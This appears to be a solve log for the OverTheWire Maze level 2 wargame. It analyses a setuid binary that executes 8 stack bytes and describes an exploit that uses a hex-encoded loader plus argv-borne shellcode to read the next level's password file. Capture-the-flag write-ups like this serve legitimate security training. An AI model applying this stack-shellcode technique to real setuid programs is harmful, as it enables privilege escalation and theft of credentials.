# OverTheWire Maze level 2 — 8-byte stack shellcode evidence

- Target: OverTheWire Maze `maze2` (`maze.labs.overthewire.org:2225`, user `maze2`; setuid `maze3`, i386 ELF, non-PIE, stack executable).
- Binary raw copy (gitignored): `memory/data/raw/train/pwn/overthewire-maze-2/maze2`.

## Static analysis

```asm
; argc must be 2
strncpy(buf_at_ebp-0xc, argv[1], 8);
mov eax, [ebp-0x10]   ; &buf
call eax              ; execute 8 controlled stack bytes
```
Stack frame: `[ebp-0x14]` holds saved `argv` pointer; `[ebp-0x10]` holds `&buf`; buf is `[ebp-0xc..-0x5]`, canary at `[ebp-0x4]`. At `call eax`, `esp = ebp-0x18`, so `[esp+4] = argv`.

## Exploit (H1)

- `scripts/exploit_maze2.py`:
  - `argv[1]` = 8-byte loader `8b442404ff209090` = `mov eax,[esp+4]; jmp dword [eax]; nop; nop`, followed by `/etc/maze_pass/maze3` (strncpy copies exactly first 8 bytes).
  - `argv[0]` = null-free i386 shellcode (checked `b"\x00" not in`): gets `argv[1]` from `[eax+4]`, adds 8 to point to path, then `int 0x80` open/read/write and exit.
  - Invoked via `os.execve(b"/maze/maze2", [SHELLCODE, arg1], os.environ)` on the game server as maze2.

## Result & verification

- Raw output length 11 (10-byte secret + newline); `secret_len=10`.
- `flag_sha256=ede0a022e5fa911bf91b68e131fa406d62866ce929df8c1c7236f3ef54f2e9b3`.
- Login verification as `maze3@maze.labs.overthewire.org:2225` succeeded (`uid=15003(maze3)`, `LOGIN_OK`).
- Plaintext password stored only in local gitignored `.private/overthewire-maze3.txt`; not in repo. Self-check only; no independent verifier.
